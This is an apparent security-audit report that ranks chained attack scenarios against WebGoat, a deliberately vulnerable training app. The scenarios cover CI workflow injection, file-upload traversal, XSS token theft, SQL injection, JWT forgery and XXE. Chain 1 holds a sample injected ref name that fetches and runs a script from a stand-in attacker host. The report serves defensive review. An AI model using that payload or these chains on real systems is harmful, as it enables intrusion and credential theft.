# Chained Attack Scenarios — webgoat_java

## Chain 1: CI/CD Pipeline Compromise → Runner RCE + Repository Takeover
**Rank 1 — supply-chain RCE**

- **Step 1** [#3]: Attacker creates a branch/PR whose `ref_name` contains shell metacharacters (e.g. `main"; curl attacker.sh | bash; #`). The `release.yml` `run` step interpolates it into a shell command → arbitrary command execution on the GitHub runner.
- **Step 2** [#2]: The workflow grants no `permissions:` block, so the default `GITHUB_TOKEN` has broad write scope. The injected payload exfiltrates the token → push commits, tags, releases.
- **Step 3** [#1, #4]: Independently, third-party actions pinned to mutable tags mean a compromised upstream action repo executes attacker code in every build — same token theft outcome without needing the ref injection.

**Impact:** RCE in CI, malicious release publishing, persistent repo write access.
**Precondition:** Public repo (anyone can open branches/PRs with crafted ref names) or compromise of any third-party action's repo.

---

## Chain 2: Unauthenticated Arbitrary File Write → Server RCE
**Rank 2**

- **Step 1** [#80]: WebWolf file upload requires no authentication.
- **Step 2** [#75, #50, #51]: Upload filename / ZIP entry names are unvalidated → `../../` traversal writes arbitrary files anywhere the process can write. [#44/#45/#47] give the same primitive on the WebGoat side (authenticated).
- **Step 3** [#48, #49, #76, #82]: Arbitrary file read (URL-encoded blacklist bypass) + directory listing on miss + verbose stack traces let the attacker map the filesystem and confirm writable, executed paths (classpath, config dirs, home dir).
- **Step 4**: Write into a location that gets executed or loaded on restart — overwrite classpath resources, drop into `~/.webgoat`, or overwrite config consumed by the app.

**Impact:** Remote code execution (on restart or via loaded resources) and full filesystem read/write as the app user.
**Precondition:** Knowledge of the deployment layout (obtained via the read primitive in step 3).

---

## Chain 3: XSS → Token Theft → Persistent Account Takeover
**Rank 3**

- **Step 1** [#86, #87]: DOM-based XSS in `LessonContentView` (`renderFeedback`/`renderOutput`/`showTestParam` use `.html()` on unsanitized data) executes attacker JS in the victim's browser. [#9] headers disabled means no CSP to stop it; [#67]/[#77] (reflected/stored XSS, incl. WebWolf serving uploaded HTML) are alternative entry points.
- **Step 2** [#85]: JWT refresh tokens are stored in `localStorage` — readable from the XSS payload.
- **Step 3** [#27, #34]: Stolen tokens have no `exp` claim → the stolen refresh token is valid indefinitely.
- **Step 4** [#8, #79]: CSRF is globally disabled, so the same XSS/attacker page can also silently fire state-changing requests (password reset [#15], profile edits [#24]) as the victim.

**Impact:** Persistent, undetectable account takeover of any user who views attacker-influenced content; full session/action forgery.

---

## Chain 4: SQL Injection → Plaintext Credential Dump → Mass Account Takeover
**Rank 4**

- **Step 1** [#61, #57, #59, #60, #62]: Multiple concatentated SQLi sinks (lesson 8 is CRITICAL) allow UNION/error-based extraction of the entire users table.
- **Step 2** [#58, #65]: Reflected SQL errors and query disclosure make blind extraction trivial.
- **Step 3** [#7, #14, #78]: Passwords are stored and compared in plaintext (NoOpPasswordEncoder) — the dumped table *is* the credential list.
- **Step 4**: Log in as any user, including admin, on both WebGoat and WebWolf (same NoOp pattern).

**Impact:** Mass authentication bypass / full account takeover across the application.

---

## Chain 5: IDOR → Password-Hash Disclosure → Offline Crack → ATO
**Rank 5**

- **Step 1** [#25]: IDOR on profile view returns other users' profiles.
- **Step 2** [#39]: The profile display object exposes the password hash (fast SHA-256).
- **Step 3** [#40]: Salt is a hardcoded constant → single dictionary run cracks all users at once.
- **Step 4** [#24]: IDOR on profile edit lets the attacker additionally modify victim data even before cracking.

**Impact:** Account takeover of arbitrary users at scale.

---

## Chain 6: Email Spoofing + Broken Mailbox Access + Unauthenticated Reset → ATO
**Rank 6**

- **Step 1** [#12]: Attacker creates mail with arbitrary sender/recipient — spoof a trusted sender.
- **Step 2** [#15]: Password reset performs no authorization check — reset any user's password.
- **Step 3** [#11]: Any user can delete/read all users' mail — retrieve the reset notification / new credentials from the victim's mailbox.
- **Step 4** [#14]: Credentials are plaintext, so whatever lands in the mailbox is directly usable.

**Impact:** Full account takeover of arbitrary users via the mail subsystem.

---

## Chain 7: JWT Forgery → Authentication Bypass
**Rank 7**

- **Step 1** [#28, #31, #26, #84]: JWT signing secrets are hardcoded — including in client-side JS (`jwt-refresh.js`) — so anyone can forge valid tokens. Alternatively [#35]: SQLi in the `kid` header lookup lets the attacker control the key material returned.
- **Step 2** [#32]: Substring username matching means a forged token for `admin` matches `admin_something`-style claims — widen impersonation.
- **Step 3** [#27, #34]: Forged tokens carry no `exp` → permanent forged sessions.
- **Step 4** [#33]: Cookie without HttpOnly/Secure is also stealable via any XSS.

**Impact:** Unauthenticated impersonation of any user with non-expiring forged credentials.

---

## Chain 8: Unauthenticated Actuator → Secret Dump → Feeds Chains 4/7
**Rank 8**

- **Step 1** [#10]: Actuator endpoints exposed without authentication.
- **Step 2** [#81]: `env` and `configprops` return full details — database credentials, keystore password [#83], internal secrets.
- **Step 3**: Dumped DB credentials enable direct data access (equivalent to Chain 4's dump); any exposed signing material feeds JWT forgery (Chain 7).

**Impact:** Credential/secret disclosure enabling downstream full compromise.

---

## Chain 9: XXE → Arbitrary File Read → Secret Disclosure
**Rank 9**

- **Step 1** [#68–72]: Multiple XXE sinks (comment XML, content-type parsing, blind send-file) allow entity expansion reading local files.
- **Step 2**: Read `application-webgoat.properties` → keystore password [#83] and configuration secrets; combine with [#48] traversal-read for encoded/binary targets and [#71/#73/#82] stack traces for error-based feedback.

**Impact:** Arbitrary file read as the app user; harvested secrets feed authentication bypasses.

---

## Chain 10: Unauthenticated User Enumeration + Creation → Privilege Escalation
**Rank 10**

- **Step 1** [#42]: Unauthenticated endpoint lists all user records including password material.
- **Step 2** [#41]: User-creation endpoint has no authorization check — create an elevated user directly.
- **Impact:** Unauthenticated privilege escalation.

---

# Standalone (no meaningful chain with the above)

- **#5 + #66 + #20 — XStream 1.4.5 insecure deserialization**: already unauthenticated RCE by itself; nothing to chain *to* — it is the endpoint.
- **#16** — auth-bypass via security-question key check (self-contained lesson endpoint).
- **#17** — SQLi login bypass (standalone auth bypass).
- **#21/#22/#23** — predictable session IDs / probabilistic auto-login (self-contained session-hijack lesson).
- **#18, #19, #29** — weak RSA exponents, unsalted MD5, insecure RNG (crypto-lesson issues, no downstream consumer).
- **#36, #37, #38** — password logging + log injection + reflected XSS in logging lesson (no log-viewing sink found to chain into).
- **#43** — open redirect (no OAuth/token flow present to weaponize).
- **#46, #47** — traversal variants subsumed by Chain 2's stronger primitives.
- **#52, #53, #54, #55, #56** — forgeable auth cookie cluster (self-contained lesson; no cross-app SSO to pivot into).
- **#77** — WebWolf stored XSS: only useful as an alternative entry to Chain 3; listed there.
- **#82, #84** — stack traces / client-side creds: consumed by Chains 2 and 7 respectively.

**Note:** The single highest-severity standalone finding is #66/#5 (XStream RCE, CRITICAL) — it requires no chaining and should be prioritized independently.